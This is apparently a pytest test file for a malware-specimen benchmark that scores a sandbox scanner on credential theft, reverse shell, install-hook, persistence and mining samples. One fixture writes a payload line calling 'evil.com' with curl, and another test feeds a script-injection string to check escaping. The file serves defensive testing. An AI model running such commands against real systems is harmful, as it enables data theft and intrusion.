from __future__ import annotations

import json
import os
import re
import shutil
import subprocess
from collections.abc import Sequence
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner

from zoo.cli import app
from zoo.qtrun import Qt, QtRun, isolations, load_selfcheck, results_json, run_tree
from zoo.scoreboard import markdown, page
from zoo.validate import validate_tree

from .conftest import EXAMPLE

HERE = Path(__file__).resolve().parent
SPECIMENS = HERE / "specimens"
FIXTURES = HERE / "fixtures" / "qt"
CONFIRMED = {
    "credential-theft/zoo-aws-paste": "confirmed",
    "exfiltration/zoo-broken-dns": "broken",
    "exfiltration/zoo-real-name": "broken",
    "exfiltration/zoo-revshell": "confirmed",
    "install-hook/zoo-npm-postinstall": "confirmed",
    "persistence/zoo-bashrc": "confirmed",
    "resource-abuse/zoo-stratum": "confirmed",
}


def recorded_log(d: Path) -> tuple[int, str, str]:
    text = (d / "qt.log").read_text()
    m = re.match(r"\$ qt .*\nexit: (\d+)\n--- stderr\n(.*)\n--- stdout\n(.*)\n\Z", text, re.S)
    assert m, d
    return int(m.group(1)), m.group(2), m.group(3)


class FakeQt:
    """Replays tests/fixtures/qt: `qt run` of a test specimen answers as it did for real."""

    def __init__(self, *, fail: str | None = None, timeout: bool = False, no_sandbox: bool = False) -> None:
        self.calls: list[list[str]] = []
        self.by_sandbox: dict[str, Path] = {}
        self.fail, self.timeout, self.no_sandbox = fail, timeout, no_sandbox

    def __call__(self, args: Sequence[str], timeout: float | None) -> subprocess.CompletedProcess[str]:
        argv = list(args)
        self.calls.append(argv)
        rest = argv[3:] if argv[1] == "--host" else argv[1:]
        sub = rest[0]
        if sub == self.fail:
            return subprocess.CompletedProcess(argv, 1, "", f"qt: {sub} broke")
        if sub == "run":
            payload = Path(argv[argv.index("--") - 1])
            name = payload.parent.relative_to(SPECIMENS).as_posix()
            d = FIXTURES / argv[argv.index("--isolation") + 1] / name
            code, err, out = recorded_log(d)
            if self.no_sandbox:
                return subprocess.CompletedProcess(argv, 1, "", "qt: cannot connect to qtd")
            sandbox = re.search(r"qt: sandbox ([0-9a-f]{12})", err)
            assert sandbox
            self.by_sandbox[sandbox.group(1)] = d
            if self.timeout:
                raise subprocess.TimeoutExpired(argv, timeout or 0, output=out.encode(), stderr=err.encode())
            return subprocess.CompletedProcess(argv, code, out, err)
        if sub == "report":
            return subprocess.CompletedProcess(argv, 0, (self.by_sandbox[argv[-1]] / "report.json").read_text(), "")
        if sub == "events":
            return subprocess.CompletedProcess(argv, 0, (self.by_sandbox[argv[-1]] / "events.jsonl").read_text(), "")
        if sub == "version":
            return subprocess.CompletedProcess(argv, 0, "qt v0.1.0\n  commit: x\n", "")
        return subprocess.CompletedProcess(argv, 0, "", "")

    def runs(self) -> list[list[str]]:
        return [c for c in self.calls if "run" in c]

    def removed(self) -> list[str]:
        return [c[-1] for c in self.calls if c[-2] == "rm"]


def test_replayed_tree(tmp_path: Path) -> None:
    fake = FakeQt()
    runner = QtRun(Qt(runner=fake), raw_dir=tmp_path / "runs")
    scores = run_tree([SPECIMENS], runner, isolations("both"), selfcheck=CONFIRMED)
    got = {(s.specimen, s.isolation): s.outcome for s in scores}
    for iso in ("gvisor", "vm"):
        assert got[("credential-theft/zoo-aws-paste", iso)] == "wrong_verdict"
        assert got[("exfiltration/zoo-broken-dns", iso)] == "broken"
        assert got[("exfiltration/zoo-revshell", iso)] == "missed"
        assert got[("persistence/zoo-bashrc", iso)] == "caught"
    assert len(scores) == 14 and all(not s.notes for s in scores if s.outcome != "broken")
    # every sandbox qt made is removed; the broken specimens never ran
    assert sorted(fake.removed()) == sorted(fake.by_sandbox) and len(fake.by_sandbox) == 10
    run = fake.runs()[0]
    assert run[1:9] == ["run", "--isolation", "gvisor", "--yes", "--offline", "--net=log", "--step-timeout", "300s"]
    assert Path(run[9]).is_absolute() and run[10:] == ["--", "sh", "-c", "sh steal.sh"]
    raw = tmp_path / "runs" / "vm" / "persistence" / "zoo-bashrc"
    assert {p.name for p in raw.iterdir()} == {"qt.log", "report.json", "events.jsonl"}


def test_results_and_scoreboards(tmp_path: Path) -> None:
    runner = QtRun(Qt(runner=FakeQt()))
    scores = run_tree([SPECIMENS], runner, ["gvisor"], selfcheck=CONFIRMED)
    data = results_json(scores, qt_version="qt v0.1.0", date="2026-12-02", levels=["gvisor"])
    gv = data["summary"]["gvisor"]
    assert gv["detection"] == {"n": 1, "of": 5, "rate": 0.2} and gv["flagged"] == {"n": 2, "of": 5, "rate": 0.4}
    assert gv["by_category"]["persistence"] == {"n": 1, "of": 1, "rate": 1.0}
    json.loads(json.dumps(data))
    md = markdown(data)
    assert "| gvisor | 1/5 (20%) | 2/5 (40%) | n/a |" in md
    assert "| credential-theft/zoo-aws-paste | gvisor | wrong verdict | suspicious (malicious) |" in md
    assert "| persistence | 1/1 (100%) |" in md
    html = page(data)
    assert html.startswith("<!DOCTYPE html>") and "default-src 'none'" in html and "<script" not in html


def test_without_a_sandbox_nothing_is_removed() -> None:
    fake = FakeQt(no_sandbox=True)
    (s,) = run_tree([SPECIMENS], QtRun(Qt(runner=fake)), ["vm"], only=["zoo-bashrc"])
    assert s.outcome == "error" and "without a sandbox: qt: cannot connect to qtd" in s.notes[0]
    assert fake.removed() == []


def test_timeout_still_scores_and_removes() -> None:
    fake = FakeQt(timeout=True)
    (s,) = run_tree([SPECIMENS], QtRun(Qt(runner=fake)), ["gvisor"], only=["zoo-bashrc"])
    assert s.outcome == "caught" and s.notes == ["qt run was stopped after 900 s"]
    assert fake.removed() == list(fake.by_sandbox)


@pytest.mark.parametrize("fail", ["report", "events"])
def test_report_failure_is_an_error_and_removes(fail: str) -> None:
    fake = FakeQt(fail=fail)
    (s,) = run_tree([SPECIMENS], QtRun(Qt(runner=fake)), ["gvisor"], only=["zoo-bashrc"])
    assert s.outcome == "error" and f"qt {fail} exited 1" in s.notes[0] and s.sandbox
    assert fake.removed() == [s.sandbox]


def test_exit_status_disagreeing_with_report_is_noted(tmp_path: Path) -> None:
    class Liar(FakeQt):
        def __call__(self, args: Sequence[str], timeout: float | None) -> subprocess.CompletedProcess[str]:
            p = super().__call__(args, timeout)
            return subprocess.CompletedProcess(p.args, 3, p.stdout, p.stderr) if "run" in args else p

    (s,) = run_tree([SPECIMENS], QtRun(Qt(runner=Liar())), ["gvisor"], only=["zoo-bashrc"])
    assert s.notes == ["qt run exited 3, its report says suspicious"]


def test_host_is_passed_through() -> None:
    fake = FakeQt()
    run_tree([SPECIMENS], QtRun(Qt("qt", "lab", runner=fake)), ["vm"], only=["zoo-bashrc"])
    assert all(c[:3] == ["qt", "--host", "lab"] for c in fake.calls)
    assert Qt(runner=fake).version() == "qt v0.1.0"


def test_selfcheck_filter_and_isolation_choice(make_specimen: Any, tmp_path: Path) -> None:
    make_specimen({**EXAMPLE, "isolation": ["vm"]})
    make_specimen({**EXAMPLE, "id": "zoo-bad"}, {"payload/x.sh": "curl https://evil.com\n"})
    fake = FakeQt()
    scores = run_tree([tmp_path / "specimens"], QtRun(Qt(runner=fake)), ["gvisor", "vm"], selfcheck={})
    assert [(s.specimen.split("/")[1], s.isolation, s.outcome) for s in scores] == [
        ("cred-ssh-key-post", "vm", "broken"),  # vm only, and not in the self-check results
        ("zoo-bad", "gvisor", "invalid"),
        ("zoo-bad", "vm", "invalid"),
    ]
    assert scores[0].notes == ["not in the self-check results"] and fake.calls == []


def test_load_selfcheck(tmp_path: Path) -> None:
    f = tmp_path / "s.json"
    f.write_text(
        json.dumps({"specimens": [{"specimen": "a/b", "status": "confirmed"}, {"specimen": "c/d", "status": "broken"}]})
    )
    assert load_selfcheck(f) == {"a/b": "confirmed", "c/d": "broken"}


def test_isolations() -> None:
    assert isolations("both") == ["gvisor", "vm"] and isolations("vm") == ["vm"]
    with pytest.raises(ValueError):
        isolations("docker")


def test_test_specimens_have_fixtures() -> None:
    for r in validate_tree(SPECIMENS):
        if CONFIRMED[r.name] == "confirmed":
            for iso in ("gvisor", "vm"):
                assert (FIXTURES / iso / r.name / "report.json").is_file(), (iso, r.name)


@pytest.mark.parametrize(
    ("args", "message"),
    [
        (["run", "--isolation", "docker"], "--isolation is vm, gvisor or both"),
        (["run", "--qt", "no-such-qt-binary"], "no-such-qt-binary not found"),
    ],
)
def test_cli_bad_arguments(args: list[str], message: str) -> None:
    r = CliRunner().invoke(app, args)
    assert r.exit_code == 2 and message in r.output


def test_scoreboards_escape_hostile_text() -> None:
    hostile = "x | y\n# <script>alert(1)</script> [z](http://a) `c` " + "A" * 500
    s = {
        "specimen": hostile, "category": "evasion", "isolation": "vm", "outcome": "missed", "verdict": "clean",
        "expected": ["malicious"], "missing": [hostile], "notes": [], "seconds": 1.0,
    }  # fmt: skip
    data = {
        "zoo": "0.1.0", "qt": "qt <b>v0.1.0</b>", "date": "2026-12-02", "isolation": ["vm"],
        "summary": {"vm": {
            "detection": {"n": 0, "of": 1, "rate": 0.0}, "flagged": {"n": 0, "of": 1, "rate": 0.0},
            "false_positives": {"n": 0, "of": 0, "rate": None}, "outcomes": {"missed": 1}, "median_seconds": 1.0,
            "by_category": {"evasion": {"n": 0, "of": 1, "rate": 0.0}},
        }},
        "scores": [s],
    }  # fmt: skip
    md = markdown(data)
    row = next(line for line in md.splitlines() if line.startswith("| x"))
    assert row.count(" | ") == 5 and r"\|" in row and r"\<script\>" in row and r"\[z\]" in row and r"\`c\`" in row
    assert "A" * 301 not in row and "..." in row
    html = page(data)
    assert "<script>" not in html and "&lt;script&gt;" in html and "<b>v0.1.0" not in html


@pytest.mark.skipif(
    not os.environ.get("ZOO_QT_ITEST") or shutil.which("qt") is None, reason="set ZOO_QT_ITEST=1 (needs qt + qtd)"
)
def test_itest_real_qt(tmp_path: Path) -> None:
    before = subprocess.run(["qt", "ls", "-q"], capture_output=True, text=True, check=True).stdout.split()
    runner = QtRun(Qt(), raw_dir=tmp_path)
    scores = run_tree([SPECIMENS], runner, ["gvisor", "vm"], only=["zoo-bashrc", "zoo-revshell"], selfcheck=CONFIRMED)
    got = {(s.specimen, s.isolation): (s.outcome, s.missing) for s in scores}
    for iso in ("gvisor", "vm"):
        assert got[("persistence/zoo-bashrc", iso)] == ("caught", [])
        assert got[("exfiltration/zoo-revshell", iso)] == (
            "missed",
            ["net_attempt: shell.zoo.test (recorded, not in the report)"],
        )
    after = subprocess.run(["qt", "ls", "-q"], capture_output=True, text=True, check=True).stdout.split()
    assert sorted(after) == sorted(before) and len(runner.removed) == 4
